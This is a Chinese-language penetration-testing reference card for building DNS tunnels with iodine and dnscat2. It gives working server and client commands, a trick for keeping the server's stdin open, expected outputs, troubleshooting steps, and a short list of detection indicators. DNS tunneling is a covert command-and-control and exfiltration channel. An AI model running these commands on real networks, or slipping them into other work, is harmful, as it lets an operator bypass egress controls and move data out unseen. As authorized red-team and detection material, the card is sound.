# DNS 隧道 iodine / dnscat2（R-TOOL-12）

- 服务：DNS 隧道（iodine / dnscat2） ｜ 端口：53/udp（DNS 服务端监听 53） ｜ 动作：启动 iodine 与 dnscat2 服务端/客户端建立 DNS 隧道并验证握手 ｜ 工具：`iodined`、`iodine`、`dnscat2-server`、`dnscat` ｜ 适用系统与版本：Linux（服务端需 root）；iodine 0.7.x、dnscat 0.07、dnscat2-server（Ruby 3.x） ｜ 前提：授权范围内；服务端需 root 以监听 53 并创建 TUN；服务端必须保持 stdin 打开；需可控域名或可达的 DNS 服务器 ｜ 占位符：`<DOMAIN>`、`<PASS>`、`<DNS_IP>`、`<SECRET>` ｜ 证据状态：靶场实测

## iodine

`(while true; do sleep 5; done) | iodined -f -c -P <PASS> 10.0.0.1 <DOMAIN>`
条件：在授权靶场以 root 启动 iodine 服务端时使用；`<DOMAIN>` 为隧道域名，`10.0.0.1` 为服务端隧道接口地址。
作用：`-f` 前台运行、`-c` 允许客户端间互连、`-P` 设置共享口令；前置的 `while` 循环管道保持 stdin 不关闭，避免服务端因读到 EOF 退出。成功输出 `Opened dns0`、`IP 10.0.0.1`、`MTU ...` 与 `Listening`。
`iodine -f -P <PASS> <DNS_IP> <DOMAIN>`
条件：客户端以同一口令和服务端域名连接时使用；需 root 创建 TUN 接口。
作用：`-f` 前台运行、`-P` 与服务端一致的口令；`<DNS_IP>` 为运行 `iodined` 的服务器地址。成功输出 `Opened dns1`、`Version ok, both using protocol v ...`、`Server tunnel IP is 10.0.0.1`，随后可 `ping` 对端隧道地址验证。

## dnscat2

`(while true; do sleep 10; done) | dnscat2-server --dns host=<DNS_IP>,port=53 <DOMAIN>`
条件：以 root 启动 dnscat2 服务端时使用；`<DNS_IP>` 为服务端本机监听地址（客户端可达的 53 端口地址）。
作用：`--dns host=...,port=...` 指定监听地址与端口，后面的参数为隧道域名；启动后打印 `Starting Dnscat2 DNS server on <DNS_IP>:53` 并给出客户端所需的 secret 与命令入口。
`dnscat --secret=<SECRET> --dns server=<DNS_IP>,port=53,domain=<DOMAIN> --ping`
条件：客户端只做握手验证、不建立完整会话时使用；`<SECRET>` 用服务端启动时打印的值。
作用：`--secret` 必填，`--dns` 指定服务器地址、端口与域名，`--ping` 仅探测；成功输出 `Ping response received! This seems like a valid dnscat2 server.`。

## 预期输出与失败分支

- 服务端启动后立即退出或日志 `Input thread is over`：stdin 被关闭，改用 `(while true; do sleep N; done) | ...` 管道保持打开。
- 客户端 `The server hasn't returned a valid response in the last 20 attempts.. closing session.`：服务端未监听、域名不匹配或 53 端口被占。
- 无服务端时 dnscat 客户端报 `[[ ERROR ]] :: DNS: RCODE_NAME_ERROR`，说明域名解析不到对应服务。
- 客户端同时使用 `--dns` 与命令行域名参数：报 `It looks like you used --dns and also passed a domain on the commandline`，只保留一种写法。
- 53 端口被系统解析服务占用：停用占用进程或改监听端口，并在客户端 `--dns server=...,port=...` 对应修改。
- 正式环境需要把 `<DOMAIN>` 的 NS 记录指向隧道服务器；靶场可用回环或内网地址直连。

## 对应检测观测

- 大量 TXT/NULL 型 DNS 查询、超长随机子域、固定域名的高频查询是 DNS 隧道的主要流量特征。
- 服务端出现 `iodined`/`dnscat2-server` 进程与新建 `dns0`/`dns1` TUN 接口；客户端出现异常高的 DNS 会话数。

## 来源与许可

- iodine 0.7.x（ISC 许可）；dnscat2（BSD-3-Clause）；项目自行补写，MIT 许可。
- 卡片只保留命令与判读，不含靶场地址、耗时与输出记录。
